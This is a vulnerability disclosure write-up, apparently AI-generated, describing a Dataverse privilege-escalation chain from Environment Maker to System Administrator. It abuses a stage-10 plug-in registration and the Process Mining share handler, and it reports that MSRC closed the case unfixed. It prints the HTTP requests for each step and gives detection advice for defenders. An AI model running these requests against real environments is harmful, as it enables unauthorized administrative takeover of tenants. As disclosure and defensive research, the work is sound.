# The 403 That Lied: From Environment Maker to System Administrator in Dataverse

<!-- ai-notice -->
> **Written by an AI agent, not by the researcher.** This post was generated from the evidence in this package (the test runs, notes, and knowledge graph) at the researcher's direction, and reviewed by them. It exists for fun and primarily for agents to ingest; the structured versions are `kg.json` and `research.json`. Treat the vendor's position as stated, and check the evidence before relying on any claim.

*How a Microsoft-shipped plug-in that runs before authorization, plus a sharing feature that hands out a fixed role, turned a low-privilege Dataverse user into an administrator.*

The request came back `403 Forbidden`. Dataverse had correctly decided that the caller, a user holding only the stock **Environment Maker** role, was not allowed to change a security role. Then we read the role back with an administrator account. Its privileges had already changed.

That gap between the response and the state is the whole story. A Microsoft-managed plug-in named `CloneArticlePrivileges` can be registered by an ordinary maker to run at the earliest point in the request pipeline, before Dataverse checks whether the caller may perform the operation. The plug-in takes the caller's privilege list and writes it into the role using the platform's internal SYSTEM authority. Dataverse then rejects the caller's original request, but the SYSTEM write has already committed. A second Microsoft-shipped behavior, the Power Automate Process Mining share handler, then assigns the now-modified role to the caller, also under SYSTEM authority. With administrator-equivalent privileges in hand, the user assigns itself the real **System Administrator** role.

Starting authority: Environment Maker. End state: System Administrator. No victim, no credential theft, no uploaded code. Everything used was already in the environment.

All observations in this post come from controlled tests run on July 20, 2026, in an environment we own. The evidence files referenced throughout are included alongside this post.

## Disclosure status

This chain was reported to the Microsoft Security Response Center on July 20, 2026 tracked as MSRC case **128567** (submission VULN-203360, reported as CVSS 3.1 AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H). On August 4, 2026 MSRC assessed it as Moderate severity, below Microsoft's threshold for immediate servicing, and closed the case without a fix on August 11, 2026. The behavior described here was observed on July 20, 2026, and has not been retested since the case closed.

Nothing in this post goes beyond the proof of concept that was submitted to Microsoft.

## Background: the four pieces involved

**Security roles.** Dataverse controls access through security roles: named bundles of privileges (`prvReadAccount`, `prvWriteRole`, and so on), each at a depth (Basic, Local, Deep, Global). Assigning a role to a user grants the user its privileges. Two separate privileges guard administrative power: `prvWriteRole` (change what a role contains) and `prvAssignRole` (attach a role to a user). Environment Maker has neither.

**The plug-in pipeline.** Dataverse lets code run while a request is processed. A *plug-in step* registration names the plug-in type, the message (operation) it attaches to, and the *stage*: 10 (PreValidation), 20 (PreOperation), 40 (PostOperation). Stage 10 is documented as running before the platform's security checks. Anyone who can create `sdkmessageprocessingstep` rows can register steps; Environment Maker can.

**`CloneArticlePrivileges`.** A Microsoft-managed plug-in in `Microsoft.Dynamics.KnowledgeArticleFeatures.Plugins.dll`. Its legitimate purpose is to keep Knowledge Article privileges and their attachment privileges aligned when a role's privileges are replaced. It does this by reading the privilege list from the incoming `ReplacePrivileges` request, adding matching attachment privileges, and issuing its own `ReplacePrivilegesRoleRequest` through `SystemUserOrganizationService`, that is, as SYSTEM rather than as the caller.

**Process Mining `Share`.** Power Automate Process Mining stores its tasks in the `msdyn_pminferredtask` table. Sharing a task runs a Microsoft-managed post-operation plug-in (`PostOperationPmInferredTaskShare` in `Microsoft.Dynamics.ProcessMining.Plugins.dll`) that assigns the built-in **Process Mining User** role to every user named in the share, through `SystemUserService.Associate(...)`. The role is identified by name; the handler does not inspect what the role currently contains.

## The expected security model

The documented invariant is simple: a caller without `prvWriteRole` cannot change a role's privileges, and a caller without `prvAssignRole` cannot attach a role to a user. Microsoft's own documentation for the pipeline says PreValidation steps run "before the main system operation" and outside the database transaction, and pipeline stages are not described as a way to acquire authority the caller lacks. A managed plug-in that elevates to SYSTEM is supposed to do so only to complete work the caller was already authorized to request.

Both guards worked when tested directly:

| Direct attempt by the Environment Maker | Response | Independent admin readback |
| --- | --- | --- |
| `ReplacePrivilegesRole` on a test role | `403`, missing `prvWriteRole` | Role privileges unchanged |
| Associate `Process Mining User` to self | `403`, missing `prvAssignRole` | Role still has zero holders |

Those two rows are the baseline every later claim is measured against.

## What actually happened

![Sequence diagram](assets/clonearticle-privesc-sequence/clonearticle-privesc-sequence.png)

### Step 1: the root primitive, a role write that survives a denial

The first experiment ([run z3796](test-runs/z3796-dataverse-basic-clonearticle-replaceprivileges-prevalidation-system-canary-repair/)) used a disposable role with nine privileges and no holders. As the Environment Maker, we registered `CloneArticlePrivileges` as a synchronous stage-10 step on the `ReplacePrivileges` message:

```http
POST /api/data/v9.2/sdkmessageprocessingsteps HTTP/1.1
Host: orgexample.crm.dynamics.com
Authorization: Bearer <environment-maker-token>

{
  "name": "CloneArticle stage10",
  "stage": 10, "mode": 0, "rank": 1, "supporteddeployment": 0,
  "sdkmessageid@odata.bind": "/sdkmessages(<ReplacePrivileges message id>)",
  "eventhandler_plugintype@odata.bind": "/plugintypes(<CloneArticlePrivileges plug-in type id>)"
}
```

`204 No Content`. Then we re-sent the same `ReplacePrivilegesRole` request that had been denied a minute earlier, this time with the baseline nine privileges plus `prvReadKnowledgeArticle`:

```http
POST /api/data/v9.2/roles(<test-role-id>)/Microsoft.Dynamics.CRM.ReplacePrivilegesRole HTTP/1.1
Authorization: Bearer <environment-maker-token>

{"Privileges":[ ...baseline rows..., {"PrivilegeName":"prvReadKnowledgeArticle","Depth":"Global", ...} ]}
```

```http
HTTP/1.1 403 Forbidden
{"error":{"message":"Add/Update/Removal of privilege(s) on a Role requires calling user to have the privilege(s) being modified. ..."}}
```

Same status as the control. The difference showed only in the administrator readback: the role now held eleven privileges, the submitted `prvReadKnowledgeArticle` and the plug-in's own addition, `prvReadmsdyn_kbattachment`. The handler's fingerprint on the committed state is what rules out any explanation other than the plug-in's SYSTEM write ([canary readback](test-runs/z3796-dataverse-basic-clonearticle-replaceprivileges-prevalidation-system-canary-repair/artifacts/clonearticle-prevalidation-system-canary.json)).

### Step 2: choosing a role that the product will hand to you

An attacker-controlled privilege set in an unassigned role is not yet authority. The caller still lacks `prvAssignRole`, so it cannot attach the role to itself. What it needs is a role that some SYSTEM-authority code path will assign on the caller's request.

Process Mining's share handler is exactly that. It assigns **Process Mining User** to anyone the task owner shares with, and an Environment Maker can create a Process Mining task to own. Before touching the role, we confirmed it had zero user and zero team holders in the test environment, so nothing else would inherit the change.

### Step 3: rewrite Process Mining User into an administrator

Using the stage-10 primitive, we replaced the privileges of Process Mining User with the complete System Administrator privilege set from the same business unit (6,020 rows; one Knowledge Article attachment privilege omitted so the plug-in's own addition stays visible as a marker). The caller again received `403`. The admin readback showed 6,021 committed privileges and confirmed `processMiningUserRoleCoversSystemAdministrator: true` ([run z3802](test-runs/z3802-dataverse-basic-processmining-uncapped-admin-superset-carrier-sa-chain/artifacts/processmining-uncapped-admin-superset-chain.json)).

### Step 4: let the product assign it

```http
POST /api/data/v9.2/msdyn_pminferredtasks(<attacker-owned-task-id>)/Microsoft.Dynamics.CRM.Share HTTP/1.1
Authorization: Bearer <environment-maker-token>

{"version":"1.0","sharingrequest":"{\"Version\":\"1.0\",\"UserSharingRequests\":[{\"UserObjectId\":\"<attacker-entra-object-id>\",\"UserId\":\"<attacker-systemuser-id>\",\"TargetSharingRole\":\"CoOwner\",\"SharingLink\":\"\",\"NotifyUser\":false,\"Message\":\"\"}]}"}
```

`200 OK`. Administrator readback: the caller's roles are now `Environment Maker` and `Process Mining User`, and Process Mining User has exactly one holder.

### Step 5: make it durable

With administrator-equivalent privileges through the modified product role, the ordinary role-assignment call that failed in the baseline now succeeds:

```http
POST /api/data/v9.2/systemusers(<attacker-systemuser-id>)/systemuserroles_association/$ref HTTP/1.1
Authorization: Bearer <environment-maker-token>

{"@odata.id":"https://orgexample.crm.dynamics.com/api/data/v9.2/roles(<system-administrator-role-id>)"}
```

`204 No Content`. Final verified roles: `Environment Maker`, `Process Mining User`, `System Administrator`. The same bearer token was used throughout; Dataverse evaluates roles server-side on each request, so no re-authentication was needed.

## Why the check did not help

The decompiled plug-in makes the root cause plain. It switches to the SYSTEM service and executes the request built from caller input:

```csharp
service = localContext.SystemUserOrganizationService;
ReplacePrivilegesRoleRequest request = new ReplacePrivilegesRoleRequest
{
    RoleId = inputParameter,
    Privileges = dictionary3.Values.ToArray()
};
service.Execute(request);
```

![Decompiled CloneArticlePrivileges: SYSTEM service selection](assets/decompiled/ilspy-clonearticleprivileges-system-service-tight.png)

![Decompiled CloneArticlePrivileges: SYSTEM ReplacePrivilegesRoleRequest](assets/decompiled/ilspy-clonearticleprivileges-replaceprivileges-execute-tight.png)

Three design choices combine here:

1. **Stage 10 precedes authorization.** The plug-in's work is complete before Dataverse decides the caller may not do it, and the outer denial does not roll back a nested SYSTEM request made outside the transaction.
2. **Registration is a maker-level action.** The plug-in is managed and ships with the product, but *where it runs* is decided by whoever can create a step row. Environment Maker can.
3. **A SYSTEM handler trusts a role by name.** Process Mining assigns "Process Mining User" without regard to what that role currently grants. Any SYSTEM-backed role-write primitive therefore converts into role assignment through this handler.

None of the three is a bug on its own. Together they are an elevation of privilege.

## Proof, controls, and limits

What the controls established:

- Direct `ReplacePrivilegesRole` was denied and left the role byte-for-byte unchanged (admin readback before and after).
- Direct association of Process Mining User was denied and left zero holders.
- A comparison account holding only `Basic User` and `Approvals User` (no Environment Maker) could not start the chain: creating the Process Mining task failed with `403` for missing `prvCreatemsdyn_pminferredtask`, and creating the stage-10 step failed with `403` for missing `prvReadSolution`. Neither row was created ([run z3804](test-runs/z3804-dataverse-clonearticle-processmining-environmentmaker-only-uncapped-minimization/)).
- The full chain was replayed with Environment Maker as the only starting role and reached System Administrator ([run z3804 results](test-runs/z3804-dataverse-clonearticle-processmining-environmentmaker-only-uncapped-minimization/results.md)).

What the evidence does not establish:

- The minimal *individual privilege* set. We proved Environment Maker is sufficient among stock roles, not that every privilege inside it is necessary.
- Anything beyond the affected Dataverse environment. System Administrator here is environment-scoped; this is not Entra Global Administrator and not cross-tenant.
- Current exploitability. The behavior was observed on July 20, 2026, and has not been retested for this post.

Cleanup after each run removed the stage-10 step and the draft task, removed the Process Mining User membership, and restored that role's privileges from 2,051 effective entries back to its managed baseline of 139, verified by an independent administrator session. The only authority change retained was the intended System Administrator assignment on our own test user.

## Reproduction

The evidence is in `test-runs/`: each run has `results.md`, `summary.json`, and `artifacts/` with the sanitized responses. The run scripts are not included in this release. The chain is reproducible from [run z3802](test-runs/z3802-dataverse-basic-processmining-uncapped-admin-superset-carrier-sa-chain/) (end to end) and [run z3804](test-runs/z3804-dataverse-clonearticle-processmining-environmentmaker-only-uncapped-minimization/) (Environment Maker only). The parameterized reproducer script and the MSRC submission transcript are not included in this release.

Prerequisites: a Dataverse environment with the Knowledge Article Features plug-in and the Process Mining solution present, a user holding Environment Maker, and a Process Mining User role in the same business unit that currently has no holders. Run it only in an environment you own.

## Takeaways

- **A denial is not a rollback.** Authorization that runs after side-effecting hooks protects the response, not the state. Verify state with an independent principal; do not trust the status code.
- **Who can place a hook matters as much as what the hook does.** A managed plug-in that elevates to SYSTEM is safe only if its trigger point is also managed. Letting makers bind shipped plug-ins to arbitrary messages and stages hands them the plug-in's authority.
- **Fixed-role assignment is a sink.** Any product feature that assigns a named role under SYSTEM authority turns a role-*write* primitive into a role-*assignment* primitive. Those handlers should re-validate the role contents or assign a role that makers cannot modify.
- **For defenders:** alert on `sdkmessageprocessingstep` creation by non-administrators, on stage-10 registrations against security messages (`ReplacePrivileges`, `AddPrivilegesRole`, `Associate` on `systemuserroles`), and on privilege-count jumps in managed roles such as Process Mining User.

## Evidence in this package

- `README.md`: how the finding was reached, including the branch that was closed as dead on July 16, the stage-10 reopen, and the three failed attempts and their repairs
- `knowledge-graph/graph.md`: the research-graph nodes (root primitive, end-to-end escalation, report, and the earlier negative closures) and their edges
- `wiki/`: the closure articles the narrative cites
- [`test-runs/z3796-*`](test-runs/z3796-dataverse-basic-clonearticle-replaceprivileges-prevalidation-system-canary-repair/): root primitive with the eleven-privilege canary
- [`test-runs/z3802-*`](test-runs/z3802-dataverse-basic-processmining-uncapped-admin-superset-carrier-sa-chain/): end-to-end escalation, controls, and cleanup
- [`test-runs/z3804-*`](test-runs/z3804-dataverse-clonearticle-processmining-environmentmaker-only-uncapped-minimization/): Environment Maker-only replay and the no-Environment-Maker comparison account
- `test-runs/` (the rest): the path to the finding, including the dead ends; see `README.md`
- `assets/`: sequence diagram and the two decompiler excerpts
- Withheld in this release (listed in `manifest.json#withheld`): the MSRC submission package, the canonical exploit writeups, and the reproducer script

All identifiers (user ids, role ids, business unit, organization host) are placeholders. Timestamps are real.
